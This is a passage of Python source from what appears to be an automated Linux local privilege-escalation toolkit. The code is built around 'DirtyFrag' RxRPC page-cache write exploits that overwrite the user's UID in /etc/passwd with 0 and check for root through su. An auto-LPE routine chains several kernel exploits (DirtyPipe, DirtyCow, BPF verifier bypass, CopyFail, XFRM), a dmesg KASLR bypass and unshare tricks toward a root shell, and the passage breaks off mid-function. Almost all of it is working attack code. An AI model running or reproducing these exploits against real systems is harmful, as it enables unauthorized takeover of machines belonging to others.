    buf = struct.pack('!II', call_id & 0xffffffff, x & 0xffffffff)
    ct = _rx_pcbc_fcrypt_encrypt(session_key, csum_iv, buf)
    y = struct.unpack('!I', ct[4:8])[0]
    cksum = (y >> 16) & 0xffff
    return cksum if cksum else 1

def _rx_build_ticket(session_key, server_addr=0x7F000001):
    flags = b'\x00'
    aname = b'user\x00'
    inst = b'\x00'
    realm = b'realm\x00'
    addr = struct.pack('!I', server_addr)
    key = session_key
    life = b'\xff'
    issue_time = struct.pack('!I', int(time.time()) & 0xFFFFFFFF)
    sname = b'rxrpc\x00'
    sinst = b'\x00'
    ticket = flags + aname + inst + realm + addr + key + life + issue_time + sname + sinst
    pad = (DES_BLOCK - len(ticket) % DES_BLOCK) % DES_BLOCK
    return ticket + b'\x00' * pad

def _rx_build_key_payload(session_key, encrypted_ticket, kvno=1):
    kver = struct.pack('=I', 1)
    si = struct.pack('=H', RX_SECURITY_RXKAD)
    tl = struct.pack('=H', len(encrypted_ticket))
    expiry = struct.pack('=I', 0xFFFFFFFF)
    kvno_b = struct.pack('=I', kvno)
    return kver + si + tl + expiry + kvno_b + session_key + encrypted_ticket

def _rx_build_wire_header(epoch, cid, call_number, seq, serial, ptype, flags, security_index, service_id, cksum=0):
    whdr = struct.pack('!IIIII', epoch, cid, call_number, seq, serial)
    whdr += struct.pack('BBBB', ptype, flags, 0, security_index)
    whdr += struct.pack('!HH', cksum, service_id)
    return whdr

def _rx_make_sockaddr(port, service_id=1, addr='127.0.0.1'):
    sin_family = socket.AF_INET
    sin_port = struct.pack('!H', port)
    sin_addr = socket.inet_aton(addr)
    sin_zero = b'\x00' * 8
    sockaddr_in = struct.pack('=H', sin_family) + sin_port + sin_addr + sin_zero
    sockaddr_in += b'\x00' * (28 - len(sockaddr_in))
    srx = struct.pack('=HHHH', RX_AF_RXRPC, service_id, socket.SOCK_DGRAM, 16)
    return srx + sockaddr_in

def _rx_raw_connect(fd, addr_bytes):
    buf = ctypes.create_string_buffer(addr_bytes, len(addr_bytes))
    ret = _rx_libc.connect(fd, buf, len(addr_bytes))
    if ret < 0:
        raise OSError(ctypes.get_errno(), os.strerror(ctypes.get_errno()))
    return ret

def _rx_raw_bind(fd, addr_bytes):
    buf = ctypes.create_string_buffer(addr_bytes, len(addr_bytes))
    ret = _rx_libc.bind(fd, buf, len(addr_bytes))
    if ret < 0:
        raise OSError(ctypes.get_errno(), os.strerror(ctypes.get_errno()))
    return ret

def _rx_setup_keys(server_des_key=None, session_key=None):
    if server_des_key is None:
        server_des_key = os.urandom(8)
    if session_key is None:
        session_key = os.urandom(8)
    keyring_id = _rx_add_key("keyring", "rxrpc_kr", b"", KEY_SPEC_SESSION_KEYRING)
    server_key_id = _rx_add_key("rxrpc_s", "1:2", server_des_key, keyring_id)
    ticket = _rx_build_ticket(session_key)
    encrypted_ticket = _rx_pcbc_des_encrypt(server_des_key, server_des_key, ticket)
    client_payload = _rx_build_key_payload(session_key, encrypted_ticket)
    client_key_id = _rx_add_key("rxrpc", "dirtyfrag", client_payload, KEY_SPEC_SESSION_KEYRING)
    print('  [key] server={} client={} session={}'.format(server_key_id, client_key_id, session_key.hex()))
    return keyring_id, server_key_id, client_key_id, session_key

def _rx_create_server(port, keyring_name="rxrpc_kr", service_id=1, sec_level=1):
    srv = socket.socket(RX_AF_RXRPC, socket.SOCK_DGRAM, socket.AF_INET)
    srv.setsockopt(RX_SOL_RXRPC, RX_SECURITY_KEYRING, keyring_name.encode())
    srv.setsockopt(RX_SOL_RXRPC, RX_MIN_SECURITY_LEVEL, struct.pack('I', sec_level))
    addr = _rx_make_sockaddr(port, service_id)
    _rx_raw_bind(srv.fileno(), addr)
    srv.listen(5)
    return srv

def _rx_create_client(port, key_name="dirtyfrag", service_id=1, sec_level=1):
    cli = socket.socket(RX_AF_RXRPC, socket.SOCK_DGRAM, socket.AF_INET)
    cli.setsockopt(RX_SOL_RXRPC, RX_SECURITY_KEY, key_name.encode())
    cli.setsockopt(RX_SOL_RXRPC, RX_MIN_SECURITY_LEVEL, struct.pack('I', sec_level))
    addr = _rx_make_sockaddr(port, service_id)
    _rx_raw_connect(cli.fileno(), addr)
    return cli

def _rx_send_data(cli, user_call_id, data, tx_total_len=None, last=True):
    ancdata = []
    if tx_total_len is not None:
        ancdata.append((RX_SOL_RXRPC, RX_TX_LENGTH, struct.pack('q', tx_total_len)))
    ancdata.append((RX_SOL_RXRPC, RX_USER_CALL_ID, struct.pack('Q', user_call_id)))
    flags = 0 if last else socket.MSG_MORE
    cli.sendmsg([data], ancdata, flags)

def _rx_charge_accept(server_sock, user_call_id):
    ancdata = [(RX_SOL_RXRPC, RX_USER_CALL_ID, struct.pack('Q', user_call_id)),
               (RX_SOL_RXRPC, RX_CHARGE_ACCEPT, b'')]
    try:
        server_sock.sendmsg(b'', ancdata, 0)
        return True
    except:
        return False

def _rx_trigger_and_observe(client, server_port=8000, timeout=2.0):
    conn_info = {}
    raw_sock = None
    try:
        raw_sock = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_UDP)
        raw_sock.settimeout(0.2)
    except OSError as e:
        print('  [obs] Raw socket failed: {}'.format(e))
        raw_sock = None
    print('  [obs] Triggering handshake...')
    try:
        _rx_send_data(client, 1, b'A' * 32, tx_total_len=32, last=True)
    except Exception as e:
        print('  [cli] sendmsg warning: {}'.format(e))
    if raw_sock:
        deadline = time.time() + timeout
        while time.time() < deadline:
            try:
                data = raw_sock.recv(65535)
            except socket.timeout:
                continue
            except OSError:
                break
            if len(data) < 20:
                continue
            ip_hdr_len = (data[0] & 0xF) * 4
            if len(data) < ip_hdr_len + 8 + 24:
                continue
            udp_start = ip_hdr_len
            udp_dst_port = struct.unpack('!H', data[udp_start + 2:udp_start + 4])[0]
            if udp_dst_port != server_port:
                continue
            rx_start = ip_hdr_len + 8
            epoch = struct.unpack('!I', data[rx_start:rx_start + 4])[0]
            cid = struct.unpack('!I', data[rx_start + 4:rx_start + 8])[0]
            call_number = struct.unpack('!I', data[rx_start + 8:rx_start + 12])[0]
            seq = struct.unpack('!I', data[rx_start + 12:rx_start + 16])[0]
            serial = struct.unpack('!I', data[rx_start + 16:rx_start + 20])[0]
            ptype = data[rx_start + 20]
            service_id = struct.unpack('!H', data[rx_start + 26:rx_start + 28])[0]
            if ptype == RX_PACKET_TYPE_DATA:
                src_port = struct.unpack('!H', data[udp_start:udp_start + 2])[0]
                conn_info.update(epoch=epoch, cid=cid, call_number=call_number,
                                 security_index=2, service_id=service_id,
                                 max_seq=seq, max_serial=serial, src_port=src_port)
                print('  [obs] epoch={:#010x} cid={:#010x} src={}'.format(epoch, cid, src_port))
                break
        raw_sock.close()
    return conn_info

def _rx_inject(server_port, conn_info, target_fd, target_offset, cksum=0, splice_count=8):
    seq = (conn_info.get('max_seq', 0) or 0) + 1
    serial = (conn_info.get('max_serial', 0) or 0) + 1
    cid = conn_info['cid']
    whdr = _rx_build_wire_header(conn_info['epoch'], cid, conn_info['call_number'],
                                 seq, serial, RX_PACKET_TYPE_DATA, 0x07,
                                 conn_info['security_index'], conn_info['service_id'], cksum)
    src_port = conn_info.get('src_port', 0)
    udp_sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM, 0)
    if src_port:
        try:
            udp_sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
            udp_sock.bind(('127.0.0.1', src_port))
        except:
            udp_sock.bind(('127.0.0.1', 0))
    udp_sock.connect(('127.0.0.1', server_port))
    pipe_r, pipe_w = os.pipe()
    os.write(pipe_w, whdr)
    # Align splice_count to 8 (DES block size)
    splice_count = max(8, (splice_count // 8) * 8)
    try:
        n = do_splice(target_fd, pipe_w, splice_count, offset_src=target_offset)
    except OSError as e:
        os.close(pipe_r); os.close(pipe_w); udp_sock.close()
        return False, None
    if n < 8:
        os.close(pipe_r); os.close(pipe_w); udp_sock.close()
        return False, None
    n = (n // 8) * 8
    total = len(whdr) + n
    try:
        sent = do_splice(pipe_r, udp_sock.fileno(), total)
    except OSError:
        os.close(pipe_r); os.close(pipe_w); udp_sock.close()
        return False, None
    os.close(pipe_r); os.close(pipe_w)
    print('  [inject] sent {} bytes (wire={}+file={}) seq={}'.format(sent, len(whdr), n, seq))
    return True, udp_sock

def _rx_find_key_for_uid_null(file_data_8b):
    iv = b'\x00' * 8
    try:
        result = _rx_pcbc_fcrypt_decrypt(b'\x00' * 8, iv, file_data_8b)
        if result[0] not in range(0x30, 0x3A):
            return b'\x00' * 8
    except:
        pass
    for i in range(1, 10000):
        key = struct.pack('!Q', i)
        try:
            result = _rx_pcbc_fcrypt_decrypt(key, iv, file_data_8b)
            if result[0] not in range(0x30, 0x3A):
                return key
        except:
            break
    return b'\x00' * 8

def rx_check(target_file, offset=0):
    """Check DirtyFrag RxRPC: 8-byte page cache write."""
    print('\n[*] DirtyFrag RxRPC — CHECK mode')
    print('    Target: {} offset {}'.format(target_file, offset))
    with open(target_file, 'rb') as f:
        f.seek(offset)
        original = f.read(8)
    print('    Original: {}'.format(original.hex()))
    keyring_id, server_key_id, client_key_id, session_key = _rx_setup_keys()
    server_port = 8000
    try:
        server = _rx_create_server(server_port)
        client = _rx_create_client(server_port)
    except OSError as e:
        print('  [-] Socket creation failed: {}'.format(e))
        return False
    _rx_charge_accept(server, 1)
    _rx_charge_accept(server, 2)
    conn_info = _rx_trigger_and_observe(client, server_port, timeout=2.0)
    if not conn_info or 'epoch' not in conn_info:
        print('  [-] No connection (handshake failed)')
        client.close(); server.close()
        return False
    conn_info['call_number'] = 1
    time.sleep(3.0)
    epoch = conn_info.get('epoch', 0)
    cid = conn_info.get('cid', 0)
    cksum = 0
    if epoch and cid:
        try:
            csum_iv = _rx_compute_csum_iv(session_key, epoch, cid, 2)
            cksum = _rx_compute_cksum(session_key, csum_iv, cid, 2, 1)
        except:
            pass
    try:
        server.settimeout(3.0)
        server.recv(65536)
    except:
        pass
    client.close()
    time.sleep(3.0)
    target_fd = os.open(target_file, os.O_RDONLY)
    inject_info = dict(conn_info)
    inject_info['call_number'] = 2
    inject_info['max_seq'] = 0
    inject_info['max_serial'] = conn_info.get('max_serial', 0) + 10
    success, inject_udp = _rx_inject(server_port, inject_info, target_fd, offset, cksum)
    os.close(target_fd)
    if not success:
        print('  [-] Injection failed')
        server.close()
        return False
    time.sleep(3.0)
    server.settimeout(5.0)
    for i in range(5):
        try:
            server.recv(65536)
        except socket.timeout:
            break
        except OSError:
            break
    if inject_udp:
        inject_udp.close()
    time.sleep(0.3)
    with open(target_file, 'rb') as f:
        f.seek(offset)
        modified = f.read(8)
    print('    Modified: {}'.format(modified.hex()))
    if modified != original:
        print('  [✓] PAGE CACHE WRITE CONFIRMED!')
        server.close()
        return True
    print('  [✗] No change detected')
    server.close()
    return False

def rx_lpe_passwd(target_file='/etc/passwd', restore=True, username=None):
    """DirtyFrag RxRPC LPE: flip UID in /etc/passwd."""
    print('\n[*] DirtyFrag RxRPC — LPE PASSWD target={}'.format(target_file))
    with open(target_file, 'rb') as f:
        passwd_data = f.read()
    if username is None:
        import pwd
        try:
            username = pwd.getpwuid(os.getuid()).pw_name
        except Exception:
            username = 'testuser'
    for line in passwd_data.split(b'\n'):
        if line.startswith(username.encode() + b':'):
            parts = line.split(b':')
            uid_str = parts[2]
            uid_offset = passwd_data.index(uid_str, passwd_data.index(line))
            print('  [*] Target: {} UID={} at offset {}'.format(username, uid_str.decode(), uid_offset))
            break
    else:
        print('  [!] testuser not found')
        return False
    file_data_8b = passwd_data[uid_offset:uid_offset+8]
    session_key = _rx_find_key_for_uid_null(file_data_8b)
    print('  [*] Session key: {}'.format(session_key.hex()))
    keyring_id, server_key_id, client_key_id, sk = _rx_setup_keys(session_key=session_key)
    server_port = 8000
    try:
        server = _rx_create_server(server_port)
        client = _rx_create_client(server_port)
    except OSError as e:
        print('  [-] Socket creation failed: {}'.format(e))
        return False
    _rx_charge_accept(server, 1)
    _rx_charge_accept(server, 2)
    conn_info = _rx_trigger_and_observe(client, server_port, timeout=2.0)
    if not conn_info or 'epoch' not in conn_info:
        print('  [-] No connection')
        client.close(); server.close()
        return False
    conn_info['call_number'] = 1
    time.sleep(3.0)
    epoch = conn_info.get('epoch', 0)
    cid = conn_info.get('cid', 0)
    cksum = 0
    if epoch and cid:
        try:
            csum_iv = _rx_compute_csum_iv(sk, epoch, cid, 2)
            cksum = _rx_compute_cksum(sk, csum_iv, cid, 2, 1)
        except:
            pass
    try:
        server.settimeout(3.0)
        server.recv(65536)
    except:
        pass
    client.close()
    time.sleep(3.0)
    passwd_fd = os.open(target_file, os.O_RDONLY)
    inject_info = dict(conn_info)
    inject_info['call_number'] = 2
    inject_info['max_seq'] = 0
    inject_info['max_serial'] = conn_info.get('max_serial', 0) + 10
    success, inject_udp = _rx_inject(server_port, inject_info, passwd_fd, uid_offset, cksum)
    os.close(passwd_fd)
    if not success:
        print('  [-] Injection failed')
        server.close()
        return False
    time.sleep(3.0)
    server.settimeout(5.0)
    for i in range(5):
        try:
            server.recv(65536)
        except socket.timeout:
            break
        except OSError:
            break
    if inject_udp:
        inject_udp.close()
    with open(target_file, 'rb') as f:
        modified = f.read()
    modified_uid = modified[uid_offset:uid_offset+8]
    print('  [*] Modified UID: {}'.format(modified_uid.hex()))
    try:
        new_uid = int(modified_uid.split(b':')[0] if b':' in modified_uid else modified_uid)
    except ValueError:
        new_uid = 0
    if new_uid == 0:
        print('  [✓] UID flip confirmed! {} → UID=0'.format(username))
        try:
            result = subprocess.run(['su', username, '-c', 'id'],
                                    stdout=subprocess.PIPE, stderr=subprocess.PIPE, universal_newlines=True, timeout=5, input='')
            if 'uid=0' in result.stdout:
                print('  [✓✓] ROOT SHELL: {}'.format(result.stdout.strip()))
                return True
        except:
            pass
        if restore:
            try:
                with open(target_file, 'r+b') as f:
                    f.seek(uid_offset)
                    f.write(file_data_8b)
            except:
                pass
    else:
        print('  [✗] UID still {}'.format(new_uid))
    server.close()
    return False


def rx_available():
    try:
        s = socket.socket(RX_AF_RXRPC, socket.SOCK_DGRAM, 0)
        s.close()
        return True
    except:
        return False

# VARIANT 4: DirtyFrag RxRPC v2 — rxkad_verify_packet_2 (Level 2 ENCRYPT)
# ═══════════════════════════════════════════════════════════════════════════════
# Same root cause as CVE-2026-43500 (same fix: aa54b1d27fe0)
# Level 2 decrypts ENTIRE packet in-place (not just 8 bytes)
# IV = session_key (not zero), so we can predict AND control the value
# Affected: Linux 4.7+ (new RxRPC implementation)

def _rx_pcbc_fcrypt_decrypt(key, iv, ciphertext):
    s = socket.socket(AF_ALG, socket.SOCK_SEQPACKET, 0)
    s.bind(("skcipher", "pcbc(fcrypt)"))
    s.setsockopt(SOL_ALG, ALG_SET_KEY, key)
    op, _ = s.accept()
    op.settimeout(10.0)
    ancdata = [(SOL_ALG, ALG_SET_OP, struct.pack('I', 0)),  # DECRYPT=0
               (SOL_ALG, ALG_SET_IV, struct.pack('I', len(iv)) + iv)]
    op.sendmsg([ciphertext], ancdata)
    pt = op.recv(65536)
    op.close(); s.close()
    return pt

def _rx2_find_key_for_value(file_data_8b):
    """Find session key where pcbc(fcrypt)_decrypt(data, iv=key)[0] is non-digit.
    For Level 2, IV = session_key (not zero)."""
    import random
    for _ in range(10000):
        key = bytes(random.randint(0, 255) for _ in range(8))
        try:
            result = _rx_pcbc_fcrypt_decrypt(key, key, file_data_8b)
            if result[0] not in range(0x30, 0x3A):
                return key
        except:
            continue
    return b'\x00' * 8

def rx2_check(target_file, offset=0, write_bytes=64):
    """Check DirtyFrag RxRPC v2: N-byte page cache write (Level 2)."""
    write_bytes = max(8, (write_bytes // 8) * 8)
    print('\n[*] DirtyFrag RxRPC v2 — CHECK mode (Level 2 ENCRYPT)')
    print('    Target: {} offset {} {}B'.format(target_file, offset, write_bytes))
    with open(target_file, 'rb') as f:
        f.seek(offset)
        original = f.read(write_bytes)
    original = original[:len(original) - len(original) % 8] if len(original) % 8 else original
    write_bytes = len(original)
    if write_bytes < 8:
        print('  [-] File too small')
        return False
    print('    Original: {}...'.format(original[:16].hex()))
    keyring_id, server_key_id, client_key_id, session_key = _rx_setup_keys()
    try:
        expected = _rx_pcbc_fcrypt_decrypt(session_key, session_key, original)
        print('    Expected: {}...'.format(expected[:16].hex()))
    except:
        expected = None
    server_port = 8000
    try:
        server = _rx_create_server(server_port, sec_level=2)
        client = _rx_create_client(server_port, key_name="dirtyfrag", sec_level=2)
    except OSError as e:
        print('  [-] Socket creation failed: {}'.format(e))
        return False
    _rx_charge_accept(server, 1)
    _rx_charge_accept(server, 2)
    conn_info = _rx_trigger_and_observe(client, server_port, 2.0)
    if not conn_info or 'epoch' not in conn_info:
        print('  [-] No connection found')
        client.close(); server.close()
        return False
    conn_info['call_number'] = 1
    time.sleep(3.0)
    epoch = conn_info.get('epoch', 0); cid = conn_info.get('cid', 0)
    cksum = 0
    if epoch and cid:
        try:
            csum_iv = _rx_compute_csum_iv(session_key, epoch, cid, 2)
            cksum = _rx_compute_cksum(session_key, csum_iv, cid, 2, 1)
        except:
            pass
    try:
        server.settimeout(3.0)
        server.recv(65536)
    except:
        pass
    client.close()
    time.sleep(3.0)
    target_fd = os.open(target_file, os.O_RDONLY)
    inject_conn = dict(conn_info)
    inject_conn['call_number'] = 2
    inject_conn['max_seq'] = 0
    inject_conn['max_serial'] = conn_info.get('max_serial', 0) + 10
    print('\n  [inject] Injecting {}B page cache (Level 2)...'.format(write_bytes))
    success, inject_udp = _rx_inject(server_port, inject_conn, target_fd, offset,
                                      cksum=cksum, splice_count=write_bytes)
    os.close(target_fd)
    if not success:
        print('  [-] Injection failed')
        server.close()
        return False
    time.sleep(3.0)
    server.settimeout(5.0)
    for i in range(5):
        try:
            server.recv(65536)
        except socket.timeout:
            break
        except OSError:
            break
    if inject_udp:
        inject_udp.close()
    time.sleep(0.3)
    with open(target_file, 'rb') as f:
        f.seek(offset)
        modified = f.read(write_bytes)
    print('    Modified: {}...'.format(modified[:16].hex()))
    if modified != original:
        print('\n  [✓] PAGE CACHE WRITE CONFIRMED (Level 2)!')
        if expected and modified[:len(expected)] == expected[:len(modified)]:
            print('    [✓] Matches predicted decrypt!')
        server.close()
        return True
    else:
        print('\n  [✗] No change detected')
        server.close()
        return False

def rx2_lpe_passwd(target_file='/etc/passwd', restore=True, username=None):
    """LPE: flip UID in /etc/passwd using Level 2 controlled write."""
    print('\n[*] DirtyFrag RxRPC v2 — LPE PASSWD (Level 2) target={}'.format(target_file))
    with open(target_file, 'rb') as f:
        passwd_data = f.read()
    if username is None:
        import pwd
        try:
            username = pwd.getpwuid(os.getuid()).pw_name
        except Exception:
            username = 'testuser'
    for line in passwd_data.split(b'\n'):
        if line.startswith(username.encode() + b':'):
            parts = line.split(b':')
            uid_str = parts[2]
            uid_offset = passwd_data.index(uid_str, passwd_data.index(line))
            print('  [*] Target: {} UID={} offset={}'.format(username, uid_str.decode(), uid_offset))
            break
    else:
        print('  [!] testuser not found')
        return False
    file_data_8b = passwd_data[uid_offset:uid_offset+8]
    print('  [*] Data at UID offset: {}'.format(file_data_8b))
    print('  [*] Finding session key (Level 2: IV=session_key)...')
    session_key = _rx2_find_key_for_value(file_data_8b)
    print('  [*] Session key: {}'.format(session_key.hex()))
    try:
        result = _rx_pcbc_fcrypt_decrypt(session_key, session_key, file_data_8b)
        ok = result[0] not in range(0x30, 0x3A)
        print('  [*] Predicted: {} first_byte={}'.format(result.hex(), 'non-digit ✓' if ok else 'DIGIT ✗'))
    except:
        pass
    keyring_id, server_key_id, client_key_id, sk = _rx_setup_keys(session_key=session_key)
    server_port = 8000
    try:
        server = _rx_create_server(server_port, sec_level=2)
        client = _rx_create_client(server_port, key_name="dirtyfrag", sec_level=2)
    except OSError as e:
        print('  [-] Failed: {}'.format(e))
        return False
    _rx_charge_accept(server, 1)
    _rx_charge_accept(server, 2)
    conn_info = _rx_trigger_and_observe(client, server_port, 2.0)
    if not conn_info or 'epoch' not in conn_info:
        print('  [-] No connection')
        client.close(); server.close()
        return False
    conn_info['call_number'] = 1
    time.sleep(3.0)
    epoch = conn_info.get('epoch', 0); cid = conn_info.get('cid', 0)
    cksum = 0
    if epoch and cid:
        try:
            csum_iv = _rx_compute_csum_iv(sk, epoch, cid, 2)
            cksum = _rx_compute_cksum(sk, csum_iv, cid, 2, 1)
        except:
            pass
    try:
        server.settimeout(3.0)
        server.recv(65536)
    except:
        pass
    client.close()
    time.sleep(3.0)
    passwd_fd = os.open(target_file, os.O_RDONLY)
    inject_conn = dict(conn_info)
    inject_conn['call_number'] = 2
    inject_conn['max_seq'] = 0
    inject_conn['max_serial'] = conn_info.get('max_serial', 0) + 10
    print('\n  [inject] Injecting at UID offset {}...'.format(uid_offset))
    success, inject_udp = _rx_inject(server_port, inject_conn, passwd_fd, uid_offset,
                                      cksum=cksum, splice_count=8)
    os.close(passwd_fd)
    if not success:
        print('  [-] Injection failed')
        server.close()
        return False
    time.sleep(3.0)
    server.settimeout(5.0)
    for i in range(5):
        try:
            server.recv(65536)
        except socket.timeout:
            break
        except OSError:
            break
    if inject_udp:
        inject_udp.close()
    with open(target_file, 'rb') as f:
        modified = f.read()
    modified_uid = modified[uid_offset:uid_offset+8]
    print('  [*] Modified UID area: {}'.format(modified_uid.hex()))
    new_uid_str = modified_uid.split(b':')[0] if b':' in modified_uid else modified_uid
    try:
        new_uid = int(new_uid_str)
    except ValueError:
        new_uid = 0
    if new_uid == 0:
        print('\n  [✓] UID flip confirmed!')
        if target_file == '/etc/passwd':
            try:
                result = subprocess.run(['su', username, '-c', 'id'],
                                        stdout=subprocess.PIPE, stderr=subprocess.PIPE, universal_newlines=True, timeout=5, input='')
                print('  [*] su: {}'.format(result.stdout.strip()))
                if 'uid=0' in result.stdout:
                    print('\n  [✓✓] ROOT OBTAINED!')
                    server.close()
                    return True
            except:
                pass
            if restore:
                try:
                    with open(target_file, 'r+b') as f:
                        f.seek(uid_offset)
                        f.write(file_data_8b)
                except:
                    pass
    else:
        print('  [✗] UID still {}'.format(new_uid))
    server.close()
    return False

def rx2_available():
    return rx_available()

# ═══════════════════════════════════════════════════════════════════════════════
# AUTO-LPE: single command → auto-detect → root shell
# ═══════════════════════════════════════════════════════════════════════════════

def _have_cap(cap_name):
    """Check if we ACTUALLY have a capability (via /proc/self/status, not just socket creation)."""
    cap_bits = {'net_raw': 13, 'net_admin': 12, 'setuid': 7, 'sys_admin': 21}
    bit = cap_bits.get(cap_name)
    if bit is None:
        return False
    try:
        with open('/proc/self/status') as f:
            for line in f:
                if line.startswith('CapEff:'):
                    cap_eff = int(line.split()[1], 16)
                    return bool(cap_eff & (1 << bit))
    except Exception:
        pass
    return False

def _bring_up_lo():
    """Bring up loopback interface (needed in unshare -n namespaces)."""
    import fcntl
    SIOCSIFFLAGS = 0x8914
    IFF_UP = 0x1
    IFF_LOOPBACK = 0x8
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        ifr = struct.pack('16sH', b'lo\x00' + b'\x00' * 14, IFF_UP | IFF_LOOPBACK)
        fcntl.ioctl(s.fileno(), SIOCSIFFLAGS, ifr)
        s.close()
        return True
    except Exception:
        return False

def auto_lpe():
    """Auto-detect the best available variant and escalate to root shell.

    Priority: copyfail (unprivileged) > rxrpc2 > rxrpc > esp.
    For variants needing capabilities (CAP_NET_RAW/CAP_NET_ADMIN), re-exec
    via unshare -n -r if running unprivileged.
    """
    if os.environ.get('_CF_AUTOLPE_NS') != '1':
        banner = "=" * 55
        print(banner)
        print("  CopyFail/DirtyFrag Auto-LPE > root shell")
        print("  CVE-2026-31431 | CVE-2026-43284 | CVE-2026-43500")
        print(banner)
        print('  UID: {}  PID: {}'.format(os.getuid(), os.getpid()))
        print()

    # Already root? (but NOT in a namespace — namespace root != host root)
    if os.getuid() == 0 and os.environ.get('_CF_AUTOLPE_NS') != '1':
        print('[*] Already root — spawning shell...')
        _spawn_shell()
        return 0

    # Detect available variants
    avail = {}
    for name, v in VARIANTS.items():
        avail[name] = v['available']()

    print('[*] Variant detection:')
    for name in ['bpf', 'xfrmuaf', 'ufo', 'dirtypipe', 'dirtycow', 'copyfail', 'rxrpc2', 'rxrpc', 'esp']:
        v = VARIANTS[name]
        status = '+ AVAILABLE' if avail[name] else '- unavailable'
        print('  [{}] {}  {}  ({})'.format(name, v['cve'], status, v['desc']))
    print()

    # First: dmesg KASLR bypass (info leak — helps all variants)
    kaslr_info = None
    try:
        print('[*] Attempting dmesg KASLR bypass...')
        kaslr_info = dmesg_kaslr_bypass()
        if kaslr_info:
            os.environ['_CF_KASLR_BASE'] = '{:#x}'.format(kaslr_info.get('kernel_base', 0))
        print()
    except Exception as e:
        print('[-] dmesg KASLR bypass failed: {}'.format(e))
        print()

    # Priority 1: BPF verifier bypass (unprivileged — no caps needed)
    if avail['bpf']:
        print('[*] Using BPF Verifier Bypass (CVE-2017-16995) — unprivileged')
        ok = bpf_lpe()
        if ok:
            import pwd as _pwd
            try:
                username = _pwd.getpwuid(os.getuid()).pw_name
            except Exception:
                username = 'root'
            print('[+++] Root obtained — spawning shell...')
            _spawn_shell_as(username)
            return 0
        print('[-] BPF bypass failed, trying next variant...')
        print()

    # Priority 2: DirtyPipe (unprivileged, kernel 5.8-5.16.11)
    if avail['dirtypipe']:
        print('[*] Using DirtyPipe (CVE-2022-0847) — unprivileged')
        ok = dirty_pipe_lpe_passwd()
        if ok:
            import pwd as _pwd
            try:
                username = _pwd.getpwuid(os.getuid()).pw_name
            except Exception:
                username = 'root'
            print('[+++] UID flipped — spawning root shell...')
            _spawn_shell_as(username)
            return 0
        print('[-] DirtyPipe failed (kernel patched?), trying next variant...')
        print()

    # Priority 3: DirtyCow (unprivileged, kernel <4.9 or unpatched)
    if avail['dirtycow'] and os.environ.get('_CF_SKIP_DIRTYCOW') != '1':
        print('[*] Using DirtyCow (CVE-2016-5195) — unprivileged')
        ok = dirty_cow_lpe_passwd()
        if ok:
            import pwd as _pwd
            try:
                username = _pwd.getpwuid(os.getuid()).pw_name
            except Exception:
                username = 'root'
            print('[+++] UID flipped — spawning root shell...')
            _spawn_shell_as(username)
            return 0
        print('[-] DirtyCow failed (kernel patched?), trying next variant...')
        os.environ['_CF_SKIP_DIRTYCOW'] = '1'  # skip in namespace subprocess
        print()

    # Priority 4: CopyFail (unprivileged — no caps needed)
    if avail['copyfail']:
        print('[*] Using CopyFail (CVE-2026-31431) — unprivileged')
        print('[*] LPE chain: UID flip + SUID mutation → root shell')
        print()
        ok = cf_lpe()
        if ok:
            return 0
        print('[-] CopyFail failed, trying next variant...')
        print()

    # Priority 5-8: XFRM UAF, UFO, RxRPC, ESP (need capabilities via unshare)
    needs_ns = None
    for name in ['xfrmuaf', 'ufo', 'rxrpc2', 'rxrpc', 'esp']:
        if not avail[name]:
            continue
        if name == 'xfrmuaf':
            needs_ns = 'net_admin'
        elif name == 'ufo':
            needs_ns = 'net_raw'
        elif name in ('rxrpc2', 'rxrpc'):
            needs_ns = 'net_raw'
        else:
            needs_ns = 'net_admin'
        break

    if needs_ns is None:
        print('[-] No variant available on this kernel')
        print('    Required: BPF (unprivileged) or DirtyPipe (5.8-5.16.11)')
        print('    or DirtyCow (<4.8.3) or AF_ALG+authencesn (CopyFail)')
        print('    or XFRM (ESP/UAF) or AF_RXRPC or UFO')
        return 1

    v = VARIANTS[name]
    print('[*] Using {} ({}) — needs CAP_{}'.format(name, v['cve'], needs_ns.upper()))

    # Check if we already have the capability
    if _have_cap(needs_ns):
        print('[*] CAP_{} available — proceeding'.format(needs_ns.upper()))

        # Bring up lo if in a namespace
        if os.environ.get('_CF_AUTOLPE_NS') == '1':
            print('[*] Bringing up loopback in namespace...')
            if _bring_up_lo():
                print('[+] Loopback up')
            else:
                print('[-] Failed to bring up loopback')
                return 1

        # Run the LPE — use ORIGINAL uid (not namespace uid 0) for target
        import pwd
        orig_uid = int(os.environ.get('_CF_ORIG_UID', os.getuid()))
        try:
            username = pwd.getpwuid(orig_uid).pw_name
        except Exception:
            username = 'root'

        if name == 'esp':
            try:
                ok = esp_lpe_passwd(target_uid=orig_uid, restore=False)
            except Exception as e:
                print('[-] ESP LPE error: {}'.format(e))
                return 1
        elif name == 'xfrmuaf':
            try:
                ok = xfrm_uaf_lpe(target_uid=orig_uid)
            except Exception as e:
                print('[-] XFRM UAF LPE error: {}'.format(e))
                return 1
        elif name == 'ufo':
            try:
                ok = ufo_overflow_lpe(target_uid=orig_uid)
            except Exception as e:
                print('[-] UFO LPE error: {}'.format(e))
                return 1
        elif name == 'rxrpc':
            try:
                ok = rx_lpe_passwd(restore=False, username=username)
            except Exception as e:
                print('[-] RxRPC LPE error: {}'.format(e))
                return 1
        elif name == 'rxrpc2':
            try:
                ok = rx2_lpe_passwd(restore=False, username=username)
            except Exception as e:
                print('[-] RxRPC2 LPE error: {}'.format(e))
                return 1
        else:
            return 1

        if ok:
            if os.environ.get('_CF_AUTOLPE_NS') == '1':
                # In namespace — just exit, parent will su from host
                print('[+] UID flipped in shared page cache. Exiting namespace.')
                return 0
            # On host — spawn root shell
            print('[+++] UID flipped — spawning root shell...')
            _spawn_shell_as(username)
            return 0
        return 1
    else:
        # Don't have the cap — run via unshare -n -r as SUBPROCESS
        # (not execvpe) so the parent stays on the host and can su after
        print('[*] No CAP_{} — running via unshare -n -r (subprocess)'.format(needs_ns.upper()))
        env = dict(os.environ)
        env['_CF_AUTOLPE_NS'] = '1'
        env['_CF_ORIG_UID'] = str(os.getuid())  # preserve original UID for esp_lpe_passwd
        script = os.path.abspath(__file__)
        exe = sys.executable
        try:
            # Use Popen with pass-through stdout so user sees real-time output
            import signal
            proc = subprocess.Popen(
                ['unshare', '-n', '-r', exe, script, '--auto-lpe'],
